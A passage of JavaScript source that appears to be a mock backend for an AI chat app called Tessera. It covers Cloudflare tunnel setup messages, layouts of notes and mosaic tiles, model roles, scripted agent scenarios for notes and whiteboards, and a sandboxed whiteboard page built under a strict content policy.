const MOCK_SERVER_KEY = crypto.createHash('sha256').update('tessera-mock-identity').digest('base64');
const CF_ZONES = [
  { id: 'zone_4f1c9a2e7b3d', name: 'example.com', account_id: 'acct_9d2e6b1f4a7c' },
  { id: 'zone_8a3e5c7d1f92', name: 'myhome.dev', account_id: 'acct_9d2e6b1f4a7c' },
];
const CF_SETUP_STEPS = (hostname) => ['Checking the token', 'Creating the tunnel', `Adding the DNS record ${hostname}`, 'Protecting it with Cloudflare Access',
  'Creating a service token for your devices', 'Starting cloudflared', 'Checking it answers'];
const CF_REMOVE_STEPS = ['Stopping cloudflared', 'Deleting the tunnel and DNS record', 'Removing the Access app'];
const CF_STEP_MS = 700;
// The engine's words when Cloudflare refuses Access (crates/core/src/remote.rs ZERO_TRUST_HELP), with Cloudflare's own.
const CF_FAIL = "Cloudflare didn't let Tessera use Access, the door that lets only your devices in. Usually that's because Zero Trust isn't turned on for this Cloudflare account yet. It's free: open https://one.dash.cloudflare.com, choose a team name and the Free plan, then try again. If it's on already, check that the token has Access: Apps and Policies · Edit and Access: Service Tokens · Edit. (Cloudflare said: Access is not enabled on this account)";
const KEY_LIFETIME = 365 * 86_400; // seconds: Cloudflare's service tokens, and what a renewal adds
/** A Cloudflare API token as the mock judges it: empty or containing "bad" is rejected. */
function checkCfToken(token) {
  const t = String(token ?? '').trim();
  if (!t) throw badRequest('paste a Cloudflare API token first');
  if (/bad/i.test(t)) throw badRequest('Cloudflare rejected this token: it needs Zone · DNS · Edit');
}
const cfProgress = (step, done, error) => broadcast({ type: 'setup_progress', task: 'cloudflare', step, done, ...(error ? { error } : {}) });
/** Runs `steps` (done: false, ~700 ms, done: true); `failAt` (index) ends that step with `error` and throws. */
async function cfSteps(steps, failAt = -1) {
  for (const [i, step] of steps.entries()) {
    cfProgress(step, false);
    await sleep(CF_STEP_MS);
    if (i === failAt) {
      cfProgress(step, true, CF_FAIL);
      throw badRequest(CF_FAIL);
    }
    cfProgress(step, true);
  }
}
function remoteStatus() {
  const r = state.remote;
  return {
    lan_urls: state.lan ? [`http://192.168.1.42:${PORT}`] : [],
    urls: [...r.urls],
    header_names: r.headers.map(([k]) => k),
    // running/connected/error: set by `mock_tunnel`; a fresh tunnel is up.
    ...(r.tunnel ? { tunnel: { hostname: r.tunnel.hostname, tunnel_id: r.tunnel.tunnel_id, running: r.tunnel.running ?? true, connected: r.tunnel.connected ?? true, ...(r.tunnel.error ? { error: r.tunnel.error } : {}), ...(r.tunnel.key_expires_at != null ? { key_expires_at: r.tunnel.key_expires_at } : {}), renewable: true } } : {}),
    web: state.legacySettings ? undefined : webAccessStatus(),
  };
}
function webAccessStatus() {
  const r = state.remote;
  const https = r.urls.find((u) => u.startsWith('https://')) ?? (r.tunnel ? `https://${r.tunnel.hostname}` : null);
  return {
    on: r.web.on,
    available: r.web.available,
    ...(https ? { url: `${https.replace(/\/+$/, '')}/web/` } : {}),
    needs_token: !!r.tunnel && !r.web.door,
    browsers: state.devices.filter((d) => d.browser).length,
  };
}
const EMPTY_MOSAICS = () => ({ version: 0, mosaics: [] });
/** A MosaicLayout from a client, checked like serde would (plus the engine's limits); private tiles dropped. */
function cleanMosaics(layout) {
  if (!layout || typeof layout !== 'object' || Array.isArray(layout)) throw badRequest('layout must be { version, mosaics }');
  const version = Number(need(layout, 'version'));
  const mosaics = need(layout, 'mosaics');
  if (!Number.isInteger(version) || version < 0 || !Array.isArray(mosaics)) throw badRequest('layout must be { version, mosaics }');
  const out = mosaics.map((m) => {
    if (!m || typeof m !== 'object') throw badRequest('each mosaic must be { id, name, layout, tiles, geometry? }');
    const tiles = need(m, 'tiles');
    if (!Array.isArray(tiles)) throw badRequest('mosaic tiles must be a list');
    return {
      id: String(need(m, 'id')), name: oneLine(String(need(m, 'name')), 60), layout: String(m.layout ?? ''),
      tiles: tiles.map((tile) => {
        if (!tile || typeof tile !== 'object') throw badRequest('each tile must be { id, session_id?, board_id? }');
        return {
          id: String(need(tile, 'id')),
          ...(tile.session_id != null ? { session_id: String(tile.session_id) } : {}),
          ...(tile.board_id != null ? { board_id: String(tile.board_id) } : {}),
          ...(tile.note_id != null ? { note_id: String(tile.note_id) } : {}),
        };
      }).filter((tile) => !(tile.session_id && state.sessions.get(tile.session_id)?.info.private)) // never stored, not even as a tile
        .filter((tile) => !tile.board_id || state.boards.has(tile.board_id)) // tiles of deleted boards are dropped
        .filter((tile) => !tile.note_id || state.notes.has(tile.note_id)), // and of deleted notes
      ...(m.geometry != null && JSON.stringify(m.geometry).length <= 64 << 10 ? { geometry: m.geometry } : {}),
    };
  });
  return { version, mosaics: out };
}
function setMosaics(layout) {
  state.mosaics = layout;
  broadcast({ type: 'mosaics_changed', layout });
  return layout;
}

// ─── model roles (engine model_roles, config roles) ─────────────────────────
const BUILTIN_ROLES = [
  ['default', 'Default', 'New chats, and anything without a model of its own.'],
  ['utility', 'Utility', 'Titles, summaries and page extracts (also @fast). Unset: each chat\'s own model.'],
  ['memory', 'Memory & learning', 'The background review that saves memories and skills. Unset: @utility, then the chat\'s own model.'],
];
const refStr = (m) => (m ? `${m.provider}/${m.model}` : undefined);
/** "provider/model" (a role's value) → ModelRef. */
function parseRef(v) {
  const i = String(v).indexOf('/');
  if (i <= 0 || i === v.length - 1) throw badRequest(`\`${v}\` isn't provider/model`);
  return { provider: v.slice(0, i), model: v.slice(i + 1) };
}
/** `@role` or `provider/model` → the model it names now (undefined when unset). */
function resolveRole(name, depth = 0) {
  if (depth > 8) return undefined;
  if (name === 'fast') name = 'utility';
  if (name === 'default') return state.serverInfo.default_model ?? undefined;
  const v = state.roles.get(name);
  if (!v) return undefined;
  if (v.startsWith('@')) return resolveRole(v.slice(1), depth + 1);
  return parseRef(v);
}
function mockJobModel(job, draftBot) {
  const bot = draftBot ?? (job.bot_id ? botById(job.bot_id) : null);
  const resolve = (m) => m?.provider === '@' ? resolveRole(m.model) : m;
  const small = job.model?.provider === '@' && job.model.model === 'utility' ? resolveRole('utility') : undefined;
  const model = resolve(job.model) ?? resolve(bot?.model) ?? state.serverInfo.default_model;
  const info = modelInfo(model);
  const thinking = snapThinking(job.thinking ?? (small ? 'low' : bot?.thinking ?? info?.default_thinking), model);
  return { model, name: info?.name ?? model.model, thinking, options: info?.thinking ?? [] };
}

function modelRoles() {
  const roles = BUILTIN_ROLES.map(([name, label, description]) => {
    const value = name === 'default' ? refStr(state.serverInfo.default_model) : state.roles.get(name);
    const resolved = name === 'memory' ? resolveRole('memory') ?? resolveRole('utility') : resolveRole(name);
    return { name, label, description, ...(value ? { value } : {}), ...(resolved ? { resolved } : {}), builtin: true };
  });
  for (const [name, value] of state.roles) {
    if (BUILTIN_ROLES.some(([n]) => n === name)) continue;
    const resolved = resolveRole(name);
    roles.push({ name, label: name, description: `Your own role: use @${name} wherever a model is chosen.`, value, ...(resolved ? { resolved } : {}), builtin: false });
  }
  return { roles };
}

// ─── notes library (engine notes, the `note` tool) ──────────────────────────
const NOTE_MAX = 200 << 10;
const NOTE_ASSET_MAX = 8 << 20;
/** A picture's type, extension and size from its first bytes (engine notes.rs picture_kind). */
function pictureKind(b) {
  if (b.subarray(0, 8).equals(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]))) return { mime: 'image/png', ext: 'png', width: b.readUInt32BE(16), height: b.readUInt32BE(20) };
  if (b[0] === 0xff && b[1] === 0xd8 && b[2] === 0xff) {
    let i = 2;
    while (i + 9 < b.length && b[i] === 0xff) {
      const m = b[i + 1];
      if (m >= 0xc0 && m <= 0xcf && m !== 0xc4 && m !== 0xc8 && m !== 0xcc) return { mime: 'image/jpeg', ext: 'jpg', width: b.readUInt16BE(i + 7), height: b.readUInt16BE(i + 5) };
      i += 2 + b.readUInt16BE(i + 2);
    }
    return { mime: 'image/jpeg', ext: 'jpg', width: 0, height: 0 };
  }
  if (b.subarray(0, 6).toString('latin1') === 'GIF89a' || b.subarray(0, 6).toString('latin1') === 'GIF87a') return { mime: 'image/gif', ext: 'gif', width: b.readUInt16LE(6), height: b.readUInt16LE(8) };
  if (b.length > 12 && b.subarray(0, 4).toString('latin1') === 'RIFF' && b.subarray(8, 12).toString('latin1') === 'WEBP') return { mime: 'image/webp', ext: 'webp', width: 0, height: 0 };
  return null;
}
/** A phone far from its server: what `save_mosaics` brings gets here this much later (ms), and with it the change and the answer (`mock_mosaics_latency { ms }`). */
let mosaicsLatency = 0;
/** A slow link: delay (ms) before `get_note` / `save_note` answer; note_updated goes out at once (`mock_note_latency { ms }`). */
let noteLatency = 0;
/** Preview pages of a note's HTML (`preview_page`): token -> HTML. */
const previewPages = new Map();
/** notes.rs `keep_note_from_agents`: no new version; every device hears of it. */
function keepNoteFromAgents(id, keep) {
  const old = state.notes.get(id);
  if (!old) throw notFound(`no note \`${id}\``);
  if (!!old.keep_from_agents === keep) return old;
  const n = { ...old, keep_from_agents: keep, all_bots: !keep };
  state.notes.set(id, n);
  broadcast({ type: 'note_updated', note: noteInfo(n) });
  return n;
}
// engine/notes.rs note_info: each line without its leading #, >, - or * marks, the title's own line left out,
// joined into one line of at most 140 characters; marks inside a line (**bold**, `code`, links) stay as written.
/** Plain words, as the server's plain_preview (util.rs) writes them. */
const notePreview = (n) => oneLine(stripMarkdown(String(n.content ?? '').split('\n')
  .map((l) => l.trim().replace(/^[#>\-* ]+/, '').replace(/^\[[ xX]\] /, ''))
  .filter((l) => l && l !== n.title && !/^\|[\s|:-]+$/.test(l))
  .map((l) => (l.startsWith('|') ? l.split('|').map((c) => c.trim()).find(Boolean) ?? '' : l)).join(' ')), 140);
const noteInfo = (n) => ({ id: n.id, title: n.title, preview: notePreview(n), version: n.version, created_at: n.created_at, updated_at: n.updated_at, ...(n.session_id ? { session_id: n.session_id } : {}), by_user: n.by_user, archived: !!n.archived, owner_opened_at: n.owner_opened_at || 0, all_bots: !n.keep_from_agents, keep_from_agents: !!n.keep_from_agents });
const NOTE_VERSION_EVERY = 10 * 60_000;
// The note fixtures use ordinary Markdown links, code spans and fenced examples.
function renameFixtureLinks(content, old, replacement) {
  let fence = '', ticks = '';
  return content.split('\n').map(line => {
    const marker = /^ {0,3}(`{3,}|~{3,})/.exec(line)?.[1];
    if (fence || marker) {
      if (!fence) fence = marker;
      else if (marker?.startsWith(fence) && line.trim() === marker) fence = '';
      ticks = '';
      return line;
    }
    if (!line || /^ {4}|^\t/.test(line)) { ticks = ''; return line; }
    return line.replace(/`+|\\.|\[\[([^\[\]\n]+)\]\]/g, (raw, inner) => {
      if (raw[0] === '`') { if (!ticks || raw === ticks) ticks = ticks ? '' : raw; return raw; }
      if (ticks || !inner) return raw;
      const field = inner.split(/[|#]/, 1)[0], name = field.trim();
      if (state.notes.has(name) || old.trim().toLowerCase() !== name.toLowerCase()) return raw;
      const start = 2 + field.length - field.trimStart().length;
      return raw.slice(0, start) + replacement + raw.slice(start + name.length);
    });
  }).join('\n');
}
/** Keep `old` before it's replaced (engine notes.rs keep_note_version): when the writer changes, else once per stretch. */
function keepNoteVersion(old, byUser, force = false, device = undefined) {
  if (!force && !old.content.trim()) return;
  const list = state.noteVersions.get(old.id) ?? [];
  const writerChanges = !!old.agent_edit === !!byUser || old.edit_device !== device;
  const stretch = !list.length || old.updated_at - list[0].updated_at >= NOTE_VERSION_EVERY;
  if (!force && !writerChanges && !stretch) return;
  list.unshift({ version: old.version, title: old.title, content: old.content, updated_at: old.updated_at, agent_edit: !!old.agent_edit, ...(old.edit_session ? { edit_session: old.edit_session } : {}) });
  state.noteVersions.set(old.id, list.slice(0, 50));
}
/**
 * Create (no id) or update a note; a stale base_version is a `conflict`, unless the note already says exactly
 * this (then nothing changes: no new version, no event). Agents' saves set `agent_edit` / `edit_session`.
 * Broadcasts note_updated.
 */
function saveNote({ id, title, content, base_version, session_id, by_user, device, client_id }) {
  title = oneLine(String(title ?? ''), 120) || 'Untitled note';
  content = String(content ?? '');
  if (Buffer.byteLength(content) > NOTE_MAX) throw badRequest('a note can be at most 200 KB');
  const t = now();
  const sid = session_id ? String(session_id) : null;
  let n;
  if (id) {
    const old = state.notes.get(id);
    if (!old) throw notFound(`no note \`${id}\``);
    if (old.title === title && old.content === content) return old;
    if (base_version != null && Number(base_version) !== old.version) throw new RpcError('conflict', 'the note changed elsewhere: fetch it and try again');
    if (by_user && old.title !== title && !/[[\]|#]/.test(title) && !state.notes.has(title) && !state.notes.has(old.title)) {
      const others = [...state.notes.values()].filter(n => n.id !== id);
      const same = (a, b) => a.trim().toLowerCase() === b.trim().toLowerCase();
      const candidates = others.filter(n => n.content.includes('[[') && n.content.toLowerCase().includes(old.title.toLowerCase()));
      if (!others.some(n => same(n.title, old.title) || same(n.title, title)) && candidates.length <= 500 && candidates.reduce((b,n) => b + Buffer.byteLength(n.content), Buffer.byteLength(content)) <= 8 << 20) {
        const own = renameFixtureLinks(content, old.title, title);
        let bytes = Buffer.byteLength(own);
        let fits = bytes <= NOTE_MAX;
        const edited = [];
        for (const ref of candidates) {
          const text = renameFixtureLinks(ref.content, old.title, title);
          if (text === ref.content) continue;
          const size = Buffer.byteLength(text);
          bytes += size;
          if (size > NOTE_MAX || bytes > 8 << 20 || old.keep_from_agents) { fits = false; break; }
          edited.push({ ...ref, content: text, version: ref.version + 1, updated_at: t, agent_edit: false, edit_session: null });
        }
        if (fits) content = own;
        for (const ref of fits ? edited : []) {
          keepNoteVersion(state.notes.get(ref.id), by_user, true);
          state.notes.set(ref.id, ref);
          broadcast({ type: 'note_updated', note: noteInfo(ref) });
        }
      }
    }
    keepNoteVersion(old, by_user, by_user && old.title !== title, device);
    n = { ...old, title, content, version: old.version + 1, updated_at: Math.max(t, old.updated_at + 1), agent_edit: !by_user, by_user: !!by_user || old.by_user, ...(by_user ? { archived: false, owner_opened_at: t } : {}) };
    delete n.edit_session;
    if (device) n.edit_device = device; else delete n.edit_device;
    if (!by_user && sid) n.edit_session = rootSession(sid);
  } else {
    if (sid && !state.sessions.has(sid)) throw notFound(`Session not found: ${sid}`);
    const again = client_id && [...state.notes.values()].find((x) => x.client_id === client_id);
    if (again) return again;
    n = { id: `note_${hex(6)}`, ...(device ? { edit_device: device } : {}), ...(client_id ? { client_id } : {}), title, content, version: 1, created_at: t, updated_at: t, ...(sid ? { session_id: sid } : {}), by_user: !!by_user, agent_edit: !by_user, ...(!by_user && sid ? { edit_session: rootSession(sid) } : {}), all_bots: true, keep_from_agents: false, archived: false, owner_opened_at: by_user ? t : 0 };
  }
  state.notes.set(n.id, n);
  broadcast({ type: 'note_updated', note: noteInfo(n) });
  return n;
}
function noteTidyPlan() {
  const agents = [...state.notes.values()].filter(n => !n.by_user && !n.archived).sort((a,b) => b.updated_at - a.updated_at || a.id.localeCompare(b.id));
  const words = s => new Set(s.toLowerCase().split(/[^\p{L}\p{N}]+/u).filter(Boolean));
  const similar = (a,b,t) => [...a].filter(w => b.has(w)).length * 100 >= new Set([...a,...b]).size * t;
  const compared = agents.slice(0,400).map(n => [n,words(n.title),words(n.content)]), used = new Set(), merges = [];
  for (let i = 0; i < compared.length; i++) {
    const [into,title,body] = compared[i]; if (used.has(into.id) || body.size < 8) continue;
    const hit = compared.slice(i+1).find(([n,t,b]) => !used.has(n.id) && !!n.keep_from_agents === !!into.keep_from_agents && Buffer.byteLength(n.content + into.content) + 80 <= NOTE_MAX && similar(title,t,60) && similar(body,b,85));
    if (hit) { used.add(into.id); used.add(hit[0].id); merges.push({ from: noteInfo(hit[0]), into: noteInfo(into) }); }
  }
  return { archive: agents.filter(n => !used.has(n.id) && now() - Math.max(n.created_at,n.owner_opened_at || 0) >= 30 * 86400000).map(noteInfo), merges };
}
function deleteNote(id) {
  if (!state.notes.delete(id)) return;
  state.noteVersions.delete(id);
  const layout = clone(state.mosaics);
  let changed = false;
  for (const m of layout.mosaics) {
    const before = m.tiles.length;
    m.tiles = m.tiles.filter((t) => t.note_id !== id);
    changed ||= m.tiles.length !== before;
  }
  if (changed) setMosaics({ ...layout, version: state.mosaics.version + 1 });
  broadcast({ type: 'note_removed', id });
}
/** `note` with `show: true`: a note tile beside the chat's tile (like ensureBoardTile). */
function ensureNoteTile(root, noteId) {
  const layout = clone(state.mosaics);
  if (layout.mosaics.some((m) => m.tiles.some((t) => t.note_id === noteId))) return;
  const tile = { id: `tile_${hex(6)}`, note_id: noteId };
  const at = layout.mosaics.map((m) => m.tiles.findIndex((t) => t.session_id === root));
  const mi = at.findIndex((i) => i >= 0);
  if (mi >= 0) layout.mosaics[mi].tiles.splice(at[mi] + 1, 0, tile);
  else if (layout.mosaics.length) layout.mosaics[0].tiles.push(tile);
  else layout.mosaics.push({ id: `mos_${hex(4)}`, name: 'Main', layout: 'dwindle', tiles: [{ id: `tile_${hex(6)}`, session_id: root }, tile] });
  layout.version = state.mosaics.version + 1;
  setMosaics(layout);
}
/** "write a note about …": the agent writes a note with the `note` tool and shows it beside the chat. */
async function scenarioNote(t, text, rec) {
  const topic = oneLine(text.replace(/^.*?\bnotes?\b\s*(about|on|for)?\s*/i, ''), 60) || 'This chat';
  const title = topic[0].toUpperCase() + topic.slice(1);
  const content = md`
## ${title}

- What we decided, in one line each
- **Open:** what still needs an answer
- Next step: keep this note up to date as we go
`;
  let note = null;
  // The note is a card in the chat; its tile opens only when asked ("show me", "open it").
  const show = /\b(show|open)\b/i.test(text);
  await t.step({
    thinking: show ? 'Keep this in a note the user can edit, and show it beside the chat as asked.' : 'Keep this in a note the user can edit.',
    text: show ? "I'll keep that in a note next to our chat." : "I'll keep that in a note.",
    calls: [{
      name: 'note', args: { action: 'create', title, content, ...(show ? { show: true } : {}) },
      exec: {
        duration: 300,
        run: async () => {
          note = saveNote({ title, content, session_id: rec.info.id, by_user: false });
          if (show) ensureNoteTile(rootSession(rec.info.id), note.id);
          return { text: `Created note ${note.id} "${note.title}" (version 1).${show ? ' It is open beside this chat.' : ''}`, details: { note: { id: note.id, title: note.title, version: note.version, action: 'create' } } };
        },
      },
    }],
  });
  await t.step({ thinking: 'Point at it.', text: show ? 'The note is in the tile beside this chat. Edit it there any time; I can read it back later.' : 'The note is saved: open it from the card above. I can read it back later.' });
}
/** Ask the devices for a picture of a board on screen (engine board look): the first image within ~10 s wins. */
function requestSnapshot(boardId, ms = 10_000) {
  const request_id = `snap_${hex(6)}`;
  return new Promise((resolve) => {
    let errors = [];
    const done = (v) => {
      clearTimeout(timer);
      state.snapshotWaits.delete(request_id);
      resolve(v);
    };
    const timer = setTimeout(() => done({ image: null, error: errors[0] ?? 'no device showed it' }), ms);
    state.snapshotWaits.set(request_id, (a) => {
      if (a.image) done(a);
      else if (a.error) errors.push(a.error);
    });
    broadcast({ type: 'board_snapshot_request', request_id, board_id: boardId });
  });
}
/** "look at the board": `whiteboard` with `action: "look"` on the chat's latest board. */
async function scenarioLook(t, text, rec) {
  const board = [...state.boards.values()].filter((b) => rootSession(b.session_id) === rootSession(rec.info.id)).sort((a, b) => b.updated_at - a.updated_at)[0];
  if (!board) {
    await t.step({ thinking: 'Nothing is shown beside this chat.', text: "There's nothing on a whiteboard beside this chat for me to look at yet." });
    return;
  }
  let seen = null;
  await t.step({
    thinking: 'Look at what the user sees on that board.',
    text: `Let me look at “${board.title}”.`,
    calls: [{
      name: 'whiteboard', args: { action: 'look', id: board.id },
      exec: {
        duration: 200,
        run: async (turn, _call, rt) => {
          // A web view is the server's own browser tab: its picture is right here (no device needed).
          if (board.content.type === 'url' || board.content.type === 'local') {
            const pic = renderTab(browserTab(board.id));
            seen = { image: { mime: pic.mime, data: pic.data, width: pic.width, height: pic.height } };
          } else {
            turn.toolOutput(rt, 'Asking a device that shows it for a picture…\n');
            seen = await requestSnapshot(board.id);
          }
          return seen.image
            ? { text: `Looked at whiteboard ${board.id} ("${board.title}"): a ${seen.image.width}×${seen.image.height} picture of what the user sees.`, details: { board: { id: board.id }, snapshot: { width: seen.image.width, height: seen.image.height } } }
            : { text: `Couldn't look at it (${seen.error}); read its content instead.`, details: { board: { id: board.id }, fallback: 'read' } };
        },
      },
    }],
  });
  await t.step({ thinking: 'Say what was seen.', text: seen?.image ? `I can see it: “${board.title}”, ${seen.image.width}×${seen.image.height}. Tell me what you'd like to change.` : `I couldn't see it on any of your devices, so I read what it contains instead.` });
}

// ─── memory review (engine review): an internal helper, never listed ────────
/** After a turn whose message said "remember", review the chat like the engine does and post what was learned. */
function startMemoryReview(parent, text) {
  if (parent.info.private || parent.info.kind !== 'chat') return;
  const model = resolveRole('memory') ?? resolveRole('utility') ?? parent.info.model; // engine memory_model()
  const rec = createSession({ kind: 'subagent', title: 'Memory review', cwd: parent.info.cwd, model, permission: 'auto', parent_id: parent.info.id, status: 'running',
    ...(parent.info.bot_id ? { bot_id: parent.info.bot_id } : {}) });
  rec.info.internal = true;
  emitSession(rec);
  later(3500, () => {
    if (!state.sessions.has(rec.info.id)) return;
    addEntry(rec, { kind: 'assistant', content: [{ type: 'text', text: 'Saved one note.' }], model: rec.info.model, usage: zeroUsage(), stop: 'stop' });
    setStatus(rec, 'idle');
    if (!state.sessions.has(parent.info.id)) return;
    const fact = oneLine(text.replace(/^.*?\bremember\b[:,]?\s*(that\s+)?/i, ''), 120) || 'What you asked to remember';
    addEntry(parent, LEARNED([{ kind: 'profile', action: 'added', text: fact[0].toUpperCase() + fact.slice(1) }]));
    emitSession(parent);
  });
}

// ─── whiteboards (engine/boards.rs, tools/board.rs, proto::board) ──────────
/** tessera_proto::board::CSP: no network at all; scripts only from the page and the libraries' folder. */
const BOARD_CSP = "default-src 'none'; script-src 'self' 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; worker-src blob:; frame-src 'none'; form-action 'none'; base-uri 'none'";
/** proto::board::meta_csp: the libraries' folder on the page's own origin named in place of 'self' (WebKit). */
const boardCsp = (host) => (host && /^[A-Za-z0-9.:\[\]-]+$/.test(host) ? BOARD_CSP.replace("'self'", `http://${host}/board-lib/`) : BOARD_CSP);
// The header also sandboxes the page wherever it opens (not allowed in its <meta>).
const boardCspHeader = (host) => `${boardCsp(host)}; sandbox allow-scripts`;
const BOARD_LIB_DIR = fileURLToPath(new URL('../../../../assets/board-lib/', import.meta.url));
const BOARD_LIBS = new Set(['three.module.js', 'three-addons/controls/OrbitControls.js', 'three-addons/controls/TrackballControls.js',
  'three-addons/renderers/CSS2DRenderer.js', 'three-addons/renderers/CSS3DRenderer.js', 'd3.js', 'chart.js']);
// The "web app the agent is building" (a `local` board); PORT+100 keeps clear of mocks run side by side.
const LOCAL_APP_PORT = Number(process.env.LOCAL_APP_PORT) || PORT + 100;

/** proto::board::COLOURS and Look::colour's defaults (dark, light). */
const BOARD_COLOURS = {
  bg: ['#141312', '#f6f2ea'], fg: ['#ece6dc', '#211e1a'], muted: ['#9b948a', '#6f685f'], faint: ['#6f6a62', '#9a948a'],
  accent: ['#d4ad5e', '#9a7431'], surface: ['#1d1b19', '#ece6da'], border: ['#34312d', '#d9d2c5'], ok: ['#5fb39e', '#2f8f76'],
  warn: ['#e0a84f', '#b07a1f'], err: ['#e8714c', '#c4532f'], info: ['#7aa2e3', '#3d6fc4'],
};
// Same inline document head as proto::board::SIZE_REPORTER.
const SIZE_REPORTER = `<script>${fs.readFileSync(path.join(BOARD_LIB_DIR, 'measure.js'), 'utf8')}</script>`;
const KEYS = fs.readFileSync(path.join(BOARD_LIB_DIR, 'keys.js'), 'utf8');
/** proto::board::Look::from_query: theme, inline, plain hex colours (known names, first wins), text size 11-24. */
function boardLook(params) {
  const look = { dark: true, inline: false, full: false, colours: {}, fs: 15 };
  for (const [k, v] of params) {
    if (k === 'theme') look.dark = v !== 'light';
    else if (k === 'inline') look.inline = v === '1';
    else if (k === 'full') look.full = v === '1';
    else if (k === 'fs') { const n = Number(v); if (/^\d+$/.test(v) && n >= 11 && n <= 24) look.fs = n; }
    else if (k in BOARD_COLOURS && /^([0-9a-f]{3,4}|[0-9a-f]{6}|[0-9a-f]{8})$/i.test(v) && !(k in look.colours)) look.colours[k] = v.toLowerCase();
  }
  return look;
}

const INLINE_STYLE = `<style>@font-face{font-family:"Hanken Grotesk";src:url(data:font/woff2;base64,${fs.readFileSync(new URL('../src/assets/fonts/hanken-grotesk-latin-wght-normal.woff2', import.meta.url)).toString('base64')}) format("woff2");font-weight:100 900;font-display:swap}${fs.readFileSync(path.join(BOARD_LIB_DIR, 'inline.css'), 'utf8')}</style>`;
const NO_PEERS = `<script>for(const k of["RTCPeerConnection","webkitRTCPeerConnection","RTCDataChannel","RTCIceTransport","RTCSctpTransport"])try{Object.defineProperty(window,k,{value:void 0,writable:false,configurable:false})}catch(e){}</script>`;

/** proto::board::document_with: the policy first, an import map for `three`, the app's colours; inline pages report their size. */
function boardDocument(html, look, host) {
  if (typeof look === 'boolean') look = { dark: look, inline: false, colours: {}, fs: 15 };
  let vars = Object.entries(BOARD_COLOURS).map(([c, [d, l]]) => `--tessera-${c}:${look.colours[c] ? `#${look.colours[c]}` : look.dark ? d : l};`).join('');
  ['accent', 'info', 'ok', 'warn', 'err', 'muted'].forEach((c, i) => { vars += `--tessera-c${i + 1}:var(--tessera-${c});`; });
  vars += `--tessera-fs:${look.fs}px`;
  const head = `<meta charset="utf-8"><meta http-equiv="Content-Security-Policy" content="${boardCsp(host)}"><meta http-equiv="x-dns-prefetch-control" content="off"><meta name="viewport" content="width=device-width,initial-scale=1"><meta name="referrer" content="no-referrer">${NO_PEERS}<script type="importmap">{"imports":{"three":"/board-lib/three.module.js","three/addons/":"/board-lib/three-addons/"}}</script><style>:root{color-scheme:${look.dark ? 'dark' : 'light'};${vars}}html,body{margin:0;background:var(--tessera-bg);color:var(--tessera-fg);font:var(--tessera-fs)/1.5 system-ui,sans-serif}</style>${look.inline ? INLINE_STYLE + SIZE_REPORTER : ''}<script${look.inline ? '' : ' data-tile'}>${KEYS}</script>`;
  return `<!doctype html><html${look.full ? ' data-full' : ''}><head>${head}</head>${html}</html>`;
}

const boardKind = (c) => c.type;
const defaultBoardTitle = (c) => ({ html: 'Whiteboard', markdown: 'Notes', image: 'Image', url: 'Web page', local: 'Web app' })[c.type] ?? 'Whiteboard';
/** The chat a board sits beside: subagents show theirs next to their parent. */
function rootSession(id) {
  for (let i = 0; i < 8; i++) {
    const info = state.sessions.get(id)?.info;
    if (info?.kind === 'subagent' && info.parent_id) id = info.parent_id;
    else break;
  }
  return id;
}
function checkBoardContent(c) {
  if (!c || typeof c !== 'object') throw badRequest('content must be one of html, markdown, image, url, local');
  switch (c.type) {
    case 'html':
      if (!String(c.html ?? '').trim()) throw badRequest('the page must not be empty');
      return { type: 'html', html: String(c.html) };
    case 'markdown':
      if (!String(c.markdown ?? '').trim()) throw badRequest('markdown must not be empty');
      return { type: 'markdown', markdown: String(c.markdown) };
    case 'image':
      if (!['image/png', 'image/jpeg', 'image/gif', 'image/webp', 'image/svg+xml'].includes(String(c.mime))) throw badRequest('images must be PNG, JPEG, GIF, WebP or SVG');
      return { type: 'image', mime: String(c.mime), data: String(c.data).replace(/^data:[^,]*,/, '').replace(/\s+/g, '') };
    case 'url': {
      let u;
      try { u = new URL(String(c.url).trim()); } catch { throw badRequest(`\`${c.url}\` isn't a URL`); }
      if (!['http:', 'https:'].includes(u.protocol) || !u.hostname) throw badRequest('only http(s) addresses can be shown');
      return { type: 'url', url: u.toString() };
    }
    case 'local': {
      const port = Number(c.port);
      const p = String(c.path || '/').trim() || '/';
      if (!Number.isInteger(port) || port <= 0 || port > 65535 || port === PORT) throw badRequest('choose the port your web app listens on');
      if (!p.startsWith('/') || p.includes('://')) throw badRequest('`local_path` must start with /');
      return { type: 'local', port, path: p };
    }
    default:
      throw badRequest(`unknown board content \`${c.type}\``);
  }
}
/** Create or update a board (engine show_board) and make sure it has a tile. */
function showBoard(sessionId, { id, title, content, byUser = false, call }, place) {
  const rec = state.sessions.get(sessionId);
  if (!rec) throw notFound(`Session not found: ${sessionId}`);
  if (rec.info.private) throw badRequest("whiteboards aren't available in private chats");
  content = checkBoardContent(content);
  const t = now();
  let board;
  if (id) {
    const b = state.boards.get(id);
    if (!b || rootSession(b.session_id) !== rootSession(sessionId)) throw notFound(`no whiteboard \`${id}\` in this conversation`);
    board = { ...b, content, title: title ? oneLine(title, 80) : b.title, version: b.version + 1, updated_at: t };
  } else {
    board = { id: `wb_${hex(7)}`, session_id: sessionId, title: (title && oneLine(title, 80)) || defaultBoardTitle(content), content, version: 1, created_at: t, updated_at: t, by_user: byUser };
  }
  // The `whiteboard` call that showed this version, known before its result.
  if (call) board.shown_by = call;
  else delete board.shown_by;
  state.boards.set(board.id, board);
  broadcast({ type: 'board_updated', board });
  if (place !== 'none') ensureBoardTile(rootSession(sessionId), board.id, place);
  return board;
}
/** engine ensure_board_tile: after the chat's tile, else the end of the first mosaic, else a new "Main" mosaic. */
function ensureBoardTile(root, boardId, place) {
  const layout = clone(state.mosaics);
  if (layout.mosaics.some((m) => m.tiles.some((t) => t.board_id === boardId))) return;
  const tile = { id: `tile_${hex(6)}`, board_id: boardId };
  let placed = false;
  // place 'first' plays a server that couldn't find the chat's tile (it was still only on the device).
  for (const m of place === 'first' ? [] : layout.mosaics) {
    const i = m.tiles.findIndex((t) => t.session_id === root);
    if (i >= 0) {
      if (m.tiles.length >= 48) return;
      m.tiles.splice(i + 1, 0, tile);
      placed = true;
      break;
    }
  }
  if (!placed) {
    if (layout.mosaics.length) {
      if (layout.mosaics[0].tiles.length >= 48) return;
      layout.mosaics[0].tiles.push(tile);
    } else {
      layout.mosaics.push({ id: `mos_${hex(4)}`, name: 'Main', layout: 'dwindle', tiles: [{ id: `tile_${hex(6)}`, session_id: root }, tile] });
    }
  }
  layout.version = state.mosaics.version + 1;
